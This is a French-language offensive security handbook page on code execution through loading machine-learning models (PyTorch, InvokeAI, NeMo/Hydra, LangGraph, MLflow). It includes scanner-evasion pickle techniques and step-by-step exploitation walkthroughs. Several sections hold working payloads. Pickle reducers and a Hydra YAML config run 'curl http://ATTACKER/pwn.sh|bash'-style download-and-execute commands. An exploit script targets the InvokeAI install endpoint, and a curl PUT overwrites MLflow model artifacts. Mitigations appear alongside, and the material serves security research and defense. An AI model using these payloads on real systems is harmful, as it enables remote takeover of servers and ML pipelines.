# <span class="translation-source-anchor" id="rce-via-les-modèles"></span><span class="translation-source-anchor" id="models-rce"></span>RCE des modèles

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="chargement-de-modèles-pour-obtenir-une-rce"></span><span class="translation-source-anchor" id="loading-models-to-rce"></span>Chargement de modèles menant à une RCE

Les modèles de Machine Learning sont généralement partagés sous différents formats, tels que ONNX, TensorFlow et PyTorch. Ces modèles peuvent être chargés sur les machines des développeurs ou dans des systèmes de production pour y être utilisés. En principe, les modèles ne devraient pas contenir de code malveillant, mais, dans certains cas, un modèle peut permettre d’exécuter du code arbitraire sur le système, soit parce qu’il s’agit d’une fonctionnalité prévue, soit à cause d’une vulnérabilité dans la bibliothèque qui le charge.

Le tableau suivant présente des vulnérabilités représentatives de cette catégorie :

| **Framework / Outil**        | **Vulnérabilité (CVE si disponible)**                                                    | **Vecteur de RCE**                                                                                                                           | **Références**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Désérialisation non sécurisée dans* `torch.load` **(CVE-2025-32434)**                                                              | Un pickle malveillant dans un checkpoint de modèle entraîne l’exécution de code (en contournant la protection `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | Une SSRF suivie du téléchargement d’un modèle malveillant entraîne l’exécution de code ; RCE par désérialisation Java dans l’API de gestion                                        | |
| **NVIDIA Merlin Transformers4Rec** | Désérialisation non sécurisée d’un checkpoint via `torch.load` **(CVE-2025-23298)**                                           | Un checkpoint non fiable déclenche un reducer pickle pendant `load_model_trainer_states_from_checkpoint` → exécution de code dans le worker ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (checkpointers SQLite/Redis) | Injection SQL et hook d’extension MessagePack non sécurisé **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Une clé `filter` contrôlée par l’utilisateur injecte une syntaxe SQL/de chemin JSON, `UNION SELECT` fabrique une fausse ligne de checkpoint, puis la désérialisation de `msgpack` importe et appelle du code Python choisi par l’attaquant | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML non sécurisé) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Le chargement d’un modèle depuis YAML utilise `yaml.unsafe_load` (exécution de code) <br> Le chargement d’un modèle comportant une couche **Lambda** exécute du code Python arbitraire          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (analyse TFLite)                                                                                          | Un modèle `.tflite` spécialement conçu déclenche un dépassement d’entier → corruption du tas (RCE potentielle)                                                      | |
| **Scikit-learn** (Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Le chargement d’un modèle via `joblib.load` exécute pickle avec une charge utile `__reduce__` de l’attaquant                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` non sécurisé) *contestée*                                                                              | `numpy.load` autorisait par défaut les tableaux d’objets sérialisés avec pickle : un fichier `.npy/.npz` malveillant déclenche l’exécution de code                                            | |
| **ONNX / ONNX Runtime**     | **CVE-2022-25882** (traversée de répertoires) <br> **CVE-2024-5187** (traversée de chemins dans une archive tar)                                                    | Le chemin des poids externes d’un modèle ONNX peut sortir du répertoire (lecture de fichiers arbitraires) <br> Une archive tar de modèle ONNX malveillante peut écraser des fichiers arbitraires (menant à une RCE) | |
| ONNX Runtime (risque de conception)  | *(Aucune CVE)* Opérations personnalisées / flux de contrôle ONNX                                                                                    | Un modèle doté d’un opérateur personnalisé nécessite le chargement de code natif fourni par l’attaquant ; des graphes de modèle complexes détournent la logique pour exécuter des calculs non prévus   | |
| **NVIDIA Triton Server**    | **CVE-2023-31036** (traversée de chemins)                                                                                          | L’utilisation de l’API de chargement de modèles avec `--model-control` activé permet une traversée de chemins relatifs afin d’écrire des fichiers (par exemple, écraser `.bashrc` pour obtenir une RCE)    | |
| **GGML (format GGUF)**      | **CVE-2024-25664 … 25668** (plusieurs débordements du tas)                                                                         | Un fichier de modèle GGUF malformé provoque des débordements de tampon sur le tas dans le parseur, permettant l’exécution de code arbitraire sur le système de la victime                     | |
| **Keras (anciens formats)**   | *(Aucune nouvelle CVE)* Ancien modèle Keras H5                                                                                         | Le code d’une couche Lambda dans un modèle HDF5 (`.h5`) malveillant s’exécute toujours au chargement (le safe_mode de Keras ne couvre pas l’ancien format : « attaque par rétrogradation ») | |
| **Autres** (général)        | *Défaut de conception* – Sérialisation pickle                                                                                         | De nombreux outils ML (par exemple, les formats de modèles fondés sur pickle et `pickle.load` de Python) exécutent du code arbitraire intégré aux fichiers de modèles, sauf si des mesures de protection sont prises | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Métadonnées non fiables transmises à `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Des métadonnées ou une configuration de modèle contrôlées par l’attaquant définissent `_target_` sur un callable arbitraire (par exemple, `builtins.exec`) → exécuté au chargement, même avec des formats « sûrs » (`.safetensors`, `.nemo`, `config.json` du dépôt) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

En outre, certains modèles Python fondés sur pickle, comme ceux utilisés par [PyTorch](https://github.com/pytorch/pytorch/security), peuvent servir à exécuter du code arbitraire sur le système s’ils ne sont pas chargés avec `weights_only=True`. Ainsi, tout modèle fondé sur pickle peut être particulièrement vulnérable à ce type d’attaque, même s’il ne figure pas dans le tableau ci-dessus.

### <span class="translation-source-anchor" id="contourner-les-vérifications-statiques-sur-les-checkpoints-basés-sur-pickle"></span><span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Contournement des vérifications statiques sur les checkpoints fondés sur pickle

Un chemin de chargement de modèle qui appelle `pickle.load()`, `joblib.load()` ou `torch.load(..., weights_only=False)` sans restriction est un point d’exécution, et non un simple parseur.<sup>[[22]](#references)</sup> Dans PyTorch 2.6, `torch.load()` utilise `weights_only=True` par défaut lorsqu’aucun module pickle personnalisé n’est fourni ; les exemples ci-dessous nécessitent un chargeur sans restriction ou une application qui désactive cette protection pour charger un objet non pris en charge.<sup>[[4]](#references)</sup> Un résultat sans alerte lors d’une analyse statique ne modifie pas cette limite de sécurité.<sup>[[21]](#references)</sup>

Consultez [Désérialisation pickle en Python](../pentesting-web/deserialization/#pickle) pour le mécanisme de base `__reduce__` et [Liste d’autorisation des imports ML de Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) pour les vérifications des imports à l’exécution.

#### <span class="translation-source-anchor" id="enregistrer-un-appelable-puis-le-résoudre-avec-ext2"></span><span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Enregistrer un callable, puis le résoudre avec `EXT2`

Un pickle peut invoquer `copyreg.add_extension` au moyen de `REDUCE`, ce qui enregistre une paire module/nom sous un code d’extension numérique choisi par l’attaquant. Un `EXT2` ultérieur résout ce code vers le callable, qu’un autre `REDUCE` peut invoquer. Le callable critique n’est donc pas l’opérande d’un opcode `GLOBAL` ou `STACK_GLOBAL`. Binarly l’a démontré avec `multiprocessing.util.spawnv_passfds` ; quatre des cinq scanners évalués ne l’ont pas détecté, tandis que SaferPickle l’a détecté. La modification du registre et la résolution par `EXT2` ont lieu au cours de la même opération de désérialisation pickle.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Il s’agit d’une ébauche d’opcodes, pas d’un checkpoint complet : le chargeur externe doit accepter le flux pickle qui l’entoure. Un scanner qui ne recherche les fonctions appelables dangereuses que dans les opérandes `GLOBAL` passe à côté de la recherche ultérieure ; un scanner qui ne prend pas en charge `EXT2` peut échouer avant de produire un verdict. Une liste d’autorisation stricte pourrait néanmoins rejeter `copyreg.add_extension` lui-même.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="masquer-des-types-dobjets-code-construits-derrière-des-fonctions-ordinaires"></span><span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Dissimuler les types d’objets code construits derrière des fonctions ordinaires

Une autre chaîne pickle peut obtenir `FunctionType` à partir de `type(copy.copy)` et `CodeType` à partir de `type(copy.copy.__code__)`, puis construire un objet code à partir du bytecode fourni, l’encapsuler dans une fonction et l’appeler. La variante publiée obtient `__code__` au moyen de `operator.methodcaller('__getattribute__', '__code__')`, si bien que le pickle n’a pas besoin d’importer l’un ou l’autre des constructeurs par son nom. La disposition des champs de `CodeType(...)` et son bytecode sont propres à chaque version de CPython ; un payload conçu pour un autre interpréteur peut échouer avant l’exécution. SaferPickle a tout de même signalé l’exemple présenté, mais a abaissé sa classification à `suspicious` ; les quatre autres scanners évalués ne l’ont pas détecté.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="déclencher-le-chargement-dun-second-modèle-à-partir-dun-argument-pickle"></span><span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Déclencher un second chargement de modèle à partir d’un argument pickle

Un pickle externe peut appeler `torch.storage._load_from_bytes` en lui passant comme argument un modèle sérialisé fourni par l’attaquant. Cette fonction appelle `torch.load(io.BytesIO(b), weights_only=False)` : le modèle imbriqué est donc désérialisé sans la restriction « weights-only », alors que, pour un scanner d’opcodes de premier niveau, il apparaît comme des octets transmis à une seule fonction appelable. Le chargement externe doit néanmoins autoriser cette fonction ; `weights_only=True` ne fait pas automatiquement accepter celle-ci par le pickle externe. Les scanners qui ne parcourent pas les octets imbriqués peuvent manquer la chaîne interne `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="résoudre-un-nom-de-module-pickle-historique-au-chargement"></span><span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Résoudre un ancien nom de module pickle au moment du chargement

Pour les protocoles pickle antérieurs à la version 3, le mécanisme `fix_imports=True` par défaut de Python associe une référence `GLOBAL` vers `commands.run` à `subprocess.run` au moyen de `_compat_pickle.IMPORT_MAPPING`. Un scanner qui compare la chaîne de module littérale à une denylist `subprocess` peut donc manquer la fonction appelée à l’exécution. Cette technique nécessite un chargeur qui conserve cette correspondance de compatibilité et accepte les arguments de l’appel obtenu.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="faire-passer-un-checkpoint-qui-nest-pas-au-format-zip-au-delà-dun-analyseur-réservé-au-zip"></span><span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Faire passer un checkpoint non ZIP au-delà d’un scanner limité aux ZIP

La sélection du format peut échouer indépendamment de l’inspection des opcodes : Binarly a constaté que ModelScan 0.8.8 dirigeait les fichiers `.bin`, `.pt`, `.pth` et `.ckpt` vers un scanner PyTorch propre au format ZIP et ignorait un flux pickle non ZIP, au lieu de se rabattre sur son scanner de pickle brut. Binarly a également décrit une ancienne structure de modèle TAR acceptée par `torch.load()`, mais que ModelScan et JFrog n’inspectaient pas. Ces lacunes sont propres à certaines versions de scanners, et non à tous les scanners de modèles.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="exécuter-du-code-avant-quun-analyseur-statique-natteigne-une-fin-malformée"></span><span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Exécuter le code avant qu’un analyseur statique n’atteigne une fin malformée

Un scanner qui parcourt intégralement un pickle avec `pickletools.genops()` peut déclencher une exception sur un opcode tronqué situé après un `REDUCE` valide. Le désérialiseur sans restriction a déjà invoqué la fonction appelable avant de rencontrer cette fin malformée, même si le chargement dans son ensemble déclenche ensuite une exception. L’échantillon signalé plaçait un `BINUNICODE` tronqué immédiatement après le `REDUCE` exécuté, ce qui faisait échouer `pickletools.genops()` alors que l’effet de bord antérieur, à savoir l’écriture d’un fichier, s’était déjà produit. Cela ne contourne un scanner que si celui-ci considère l’erreur d’analyse comme un résultat sain ou ignore le fichier. Cette technique n’est utile que si l’effet de bord importe sans qu’un modèle soit renvoyé avec succès ; une cible qui exige un chargement complet peut rejeter l’artefact.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Métadonnées Hydra → RCE (fonctionne même avec safetensors)

`hydra.utils.instantiate()` importe et appelle toute fonction désignée par un nom qualifié `_target_` dans un objet de configuration ou de métadonnées. Lorsque des bibliothèques telles que Hugging Face Transformers transmettent des **métadonnées de modèle non fiables** à `instantiate()`, un attaquant peut fournir une fonction appelable et des arguments qui s’exécutent immédiatement pendant le chargement du modèle (sans nécessiter pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Exemple de payload (fonctionne dans `.nemo` `model_config.yaml`, dans le dépôt `config.json`, ou dans `__metadata__` au sein de `.safetensors`) :

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Points clés :
- Déclenché avant l’initialisation du modèle dans NeMo `restore_from/from_pretrained`, les codeurs HuggingFace d’uni2TS et les chargeurs de FlexTok.
- La liste de blocage de chaînes d’Hydra peut être contournée au moyen d’autres chemins d’importation (p. ex., `enum.bltns.eval`) ou de noms résolus par l’application (p. ex., `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok analyse également les métadonnées converties en chaînes avec `ast.literal_eval`, ce qui permet un déni de service (DoS) par saturation du processeur ou de la mémoire avant l’appel à Hydra.

### <span class="translation-source-anchor" id="--rce-dans-invokeai-via-torchload-cve-2024-12029"></span><span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕  Exécution de code à distance dans InvokeAI via `torch.load` (CVE-2024-12029)

`InvokeAI` est une interface web open source populaire pour Stable-Diffusion. Les versions **5.3.1 – 5.4.2** exposent le point de terminaison REST `/api/v2/models/install`, qui permet aux utilisateurs de télécharger et de charger des modèles depuis des URL arbitraires.<sup>[[1]](#references)</sup>

En interne, le point de terminaison finit par appeler :

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Lorsque le fichier fourni est un **checkpoint PyTorch (`*.ckpt`)**, `torch.load` effectue une **désérialisation pickle**.  Comme le contenu provient directement de l’URL contrôlée par l’utilisateur, un attaquant peut intégrer dans le checkpoint un objet malveillant doté d’une méthode `__reduce__` personnalisée ; cette méthode est exécutée **pendant la désérialisation**, ce qui entraîne une **exécution de code à distance (RCE)** sur le serveur InvokeAI.

La vulnérabilité a reçu l’identifiant **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="procédure-dexploitation"></span><span class="translation-source-anchor" id="exploitation-walk-through"></span>Déroulement de l’exploitation

1. Créer un checkpoint malveillant :

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Hébergez `payload.ckpt` sur un serveur HTTP que vous contrôlez (par exemple, `http://ATTACKER/payload.ckpt`).
3. Déclenchez l’endpoint vulnérable (aucune authentification requise) :

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Lorsque InvokeAI télécharge le fichier, il appelle `torch.load()` → le gadget `os.system` s’exécute et l’attaquant obtient la capacité d’exécuter du code dans le contexte du processus InvokeAI.

Exploit prêt à l’emploi : le module **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatise l’ensemble de la procédure.<sup>[[3]](#references)</sup>

#### Conditions

•  InvokeAI 5.3.1-5.4.2 (option d’analyse définie sur **false** par défaut)
•  `/api/v2/models/install` accessible à l’attaquant
•  Le processus dispose des autorisations nécessaires pour exécuter des commandes shell

#### <span class="translation-source-anchor" id="mitigations"></span>Mesures d’atténuation

* Effectuez la mise à niveau vers **InvokeAI ≥ 5.4.3** – le correctif définit `scan=True` par défaut et effectue une analyse à la recherche de logiciels malveillants avant la désérialisation.<sup>[[2]](#references)</sup>
* Lors du chargement programmatique de checkpoints, utilisez `torch.load(file, weights_only=True)` ou la nouvelle fonction auxiliaire [`torch.load_safe`](https://pytorch.org/docs/stable/serialization.html#security).
* Imposez des listes d’autorisation / des signatures pour les sources de modèles et exécutez le service avec le minimum de privilèges.

> ⚠️ N’oubliez pas que **tout** format fondé sur Python pickle (y compris de nombreux fichiers `.pt`, `.pkl`, `.ckpt`, `.pth`) présente un risque intrinsèque lorsqu’il est désérialisé à partir de sources non fiables.

---

Exemple de mesure d’atténuation ponctuelle si vous devez continuer à faire fonctionner d’anciennes versions d’InvokeAI derrière un proxy inverse :

```nginx
location /api/v2/models/install {
    deny all;                       # block direct Internet access
    allow 10.0.0.0/8;               # only internal CI network can call it
}
```

### <span class="translation-source-anchor" id="-rce-dans-nvidia-merlin-transformers4rec-via-torchload-non-sécurisé-cve-2025-23298"></span><span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE dans NVIDIA Merlin Transformers4Rec via l’utilisation non sécurisée de `torch.load` (CVE-2025-23298)

Transformers4Rec de NVIDIA (qui fait partie de Merlin) comportait un chargeur de checkpoints non sécurisé qui appelait directement `torch.load()` sur des chemins fournis par l’utilisateur. Comme `torch.load` repose sur `pickle` de Python, un checkpoint contrôlé par un attaquant peut exécuter du code arbitraire au moyen d’une fonction de réduction pendant la désérialisation.<sup>[[5]](#references)</sup>

Chemin vulnérable (avant le correctif) : `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Pourquoi cela mène à une RCE : dans Python pickle, un objet peut définir une fonction de réduction (`__reduce__`/`__setstate__`) qui renvoie un objet appelable et des arguments. L’objet appelable est exécuté pendant la désérialisation. Si un tel objet est présent dans un checkpoint, il s’exécute avant que les poids ne soient utilisés.

Exemple minimal de checkpoint malveillant :

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Vecteurs de diffusion et portée de la compromission :
- Checkpoints/modèles piégés partagés via des dépôts, des buckets ou des registres d’artefacts
- Pipelines automatisés de reprise ou de déploiement qui chargent automatiquement les checkpoints
- L’exécution se produit dans les workers d’entraînement ou d’inférence, souvent avec des privilèges élevés (par exemple, root dans des conteneurs)

Correctif : le commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) a remplacé l’utilisation directe de `torch.load()` par un désérialiseur restreint, fondé sur une liste d’autorisation et implémenté dans `transformers4rec/utils/serialization.py`. Le nouveau chargeur valide les types et les champs, et empêche l’invocation de fonctions appelables arbitraires pendant le chargement.<sup>[[7]](#references)</sup>

Recommandations de protection propres aux checkpoints PyTorch :
- Ne désérialisez pas de données non fiables avec pickle. Privilégiez, lorsque c’est possible, les formats non exécutables comme [Safetensors](https://huggingface.co/docs/safetensors/index) ou ONNX.
- Si vous devez utiliser la sérialisation PyTorch, assurez-vous d’utiliser `weights_only=True` (pris en charge dans les versions récentes de PyTorch) ou un désérialiseur personnalisé fondé sur une liste d’autorisation, semblable à celui du correctif de Transformers4Rec.<sup>[[4]](#references)</sup>
- Imposez la vérification de la provenance et des signatures des modèles, et isolez la désérialisation dans une sandbox (seccomp/AppArmor ; utilisateur non-root ; système de fichiers restreint et aucune sortie réseau).
- Surveillez les processus enfants inattendus lancés par les services de ML au moment du chargement des checkpoints ; tracez l’utilisation de `torch.load()`/`pickle`.

Références du POC et des versions vulnérable et corrigée :<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Chargeur vulnérable avant correctif : https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC de checkpoint malveillant : https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Chargeur après correctif : https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="exemple--concevoir-un-modèle-pytorch-malveillant"></span><span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Exemple – création d’un modèle PyTorch malveillant

- Créez le modèle :

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Chargez le modèle :

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="désérialisation-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span><span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Désérialisation dans Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Le modèle FaceDetection-DSFD de Tencent expose un point de terminaison `resnet` qui désérialise des données contrôlées par l’utilisateur. ZDI a confirmé qu’un attaquant distant peut amener une victime à charger une page ou un fichier malveillant, lui faire envoyer un objet sérialisé spécialement conçu à ce point de terminaison et déclencher une désérialisation en tant que `root`, entraînant une compromission complète.

Le déroulement de l’exploitation est similaire à celui des attaques classiques contre pickle :

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Tout gadget accessible lors de la désérialisation (constructeurs, `__setstate__`, callbacks de framework, etc.) peut être exploité de la même manière, que le transport passe par HTTP, WebSocket ou un fichier déposé dans un répertoire surveillé.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>Injection SQL dans le checkpointer LangGraph → RCE via MessagePack

Cette chaîne d'attaque est intéressante, car l'attaquant **n'a pas besoin de téléverser un fichier de modèle malveillant**. L'application expose plutôt une **API de persistance d'agent IA** (`get_state_history(..., filter=...)`), et les entrées utilisateur parviennent au constructeur de requêtes du checkpointer.

#### <span class="translation-source-anchor" id="1-sqli-structurelle-dans-les-filtres-de-métadonnées"></span><span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Injection SQL structurelle dans les filtres de métadonnées

Un schéma SQLite vulnérable se présentait ainsi :

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

La valeur est liée plus tard, mais `query_key` est concaténé dans la **chaîne de chemin JSON**. Ainsi, un `'` dans la clé du dictionnaire permet de sortir de `'$.{query_key}'` et d’injecter du SQL. La même leçon s’applique aux **chemins JSON, identifiants, opérateurs, `LIMIT` et champs TTL** : les paramètres substituables ne protègent que les valeurs, pas la syntaxe structurelle des requêtes.

#### <span class="translation-source-anchor" id="2-union-select-peut-cibler-des-sinks-en-aval-pas-seulement-voler-des-données"></span><span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` peut cibler des points d’exploitation en aval, et pas seulement permettre le vol de données

La requête renvoie `type` et les octets `checkpoint` sérialisés, qui sont ensuite utilisés comme suit :

```python
self.serde.loads_typed((type, checkpoint))
```

Cela signifie qu’une SQLi dans la clause `WHERE` peut injecter une **fausse ligne de résultat** :

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Si le code traite, désérialise, écrit ou exécute ensuite une colonne sélectionnée, associez cette colonne à sa destination. Dans ce cas, la fausse ligne transforme l’injection SQL en **désérialisation contrôlée par l’attaquant**.

#### <span class="translation-source-anchor" id="3-les-hooks-dextension-messagepack-non-sécurisés-sont-équivalents-à-des-gadgets-de-code"></span><span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Les hooks d’extension MessagePack non sécurisés équivalent à des gadgets d’exécution de code

Le chemin `msgpack` de LangGraph utilisait un hook d’extension personnalisé qui décompressait un tuple imbriqué et exécutait :

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Ainsi, un objet d’extension MessagePack encodant l’équivalent de `("os", "system", "id > /tmp/pwned")` importe `os`, résout `system` et exécute la commande. Lors de l’audit de frameworks d’IA, examinez les **fonctions de reconstitution personnalisées pour MessagePack/JSON/pickle** à la recherche d’importations dynamiques, de réflexion ou d’appels arbitraires à des fonctions.

#### <span class="translation-source-anchor" id="4-modèle-daudit-pratique-pour-les-frameworks-dagent"></span><span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Méthode pratique d’audit des frameworks d’agents

Examinez toute entrée contrôlée par l’utilisateur qui atteint :
- les API de consultation de l’historique des états, de la mémoire, des relectures ou des checkpoints
- les générateurs de filtres structurés qui produisent des fragments de requêtes SQL ou Redis
- les désérialiseurs personnalisés (`pickle`, `msgpack`, hooks d’objet `json`, constructeurs YAML)
- les chemins de récupération qui font confiance aux lignes renvoyées par la couche de persistance

Cette chaîne précise affectait les déploiements LangGraph auto-hébergés utilisant des checkpointers **SQLite** ou **Redis** lorsque des utilisateurs non fiables pouvaient contrôler `filter`. Les versions corrigées indiquées dans la divulgation étaient `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` et `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="écrasement-dartefact-mlflow-pyfunc-menant-à-une-exécution-de-code-à-distance-via-pickle"></span><span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Écrasement d’un artefact MLflow PyFunc menant à une RCE via pickle

Un modèle MLflow PyFunc créé à partir d’un `PythonModel` peut stocker l’objet sérialisé sous le nom `python_model.pkl`. Les métadonnées du modèle désignent `mlflow.pyfunc.model` comme chargeur, et l’implémentation de MLflow utilise ce nom de fichier pour le modèle Python enregistré. Par conséquent, un accès en écriture au stockage des artefacts peut permettre l’exécution de code dans une autre application qui chargera ensuite le modèle.<sup>[[17]](#references)[[18]](#references)</sup>

La chaîne exploitable est **autorisation d’écriture sur les artefacts → remplacement du fichier pickle → rechargement de celui-ci par une application d’inférence**. Pour une expérience utilisant une racine `mlflow-artifacts:/...` accessible par proxy, recensez le chemin des artefacts de l’expérience, de l’exécution et du modèle. Le serveur de suivi expose `GET` et `PUT` sur `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Un réducteur minimal peut exécuter une commande dès que le programme qui utilise l’artefact le désérialise avec pickle. Générer la charge utile avec la version de Python déclarée dans `MLmodel` évite les problèmes de compatibilité.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Déclenchez l’opération qui **charge le modèle existant**, comme une prédiction, une évaluation ou un déploiement. Ne relancez pas d’abord l’entraînement, car il pourrait remplacer l’artefact malveillant par un nouveau modèle. Une erreur de l’application ne prouve pas que l’exploitation a échoué : le reducer renvoie le code de sortie entier de la commande au lieu d’un modèle utilisable. Commencez par un effet observable, comme une requête ICMP ou un rappel HTTP, puis remplacez-le par la charge utile finale.<sup>[[20]](#references)</sup>

Pendant l’évaluation, distinguez l’autorisation de créer un run de celle d’écraser les artefacts appartenant à un autre run. Vérifiez l’authentification et les autorisations de modification propres à chaque run, examinez les modifications inattendues de `python_model.pkl`, et considérez la provenance et l’intégrité du modèle comme faisant partie de la frontière d’exécution. Le code actuel de MLflow permet également de définir `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` et recommande les artefacts models-from-code plutôt que le chargement de données cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>
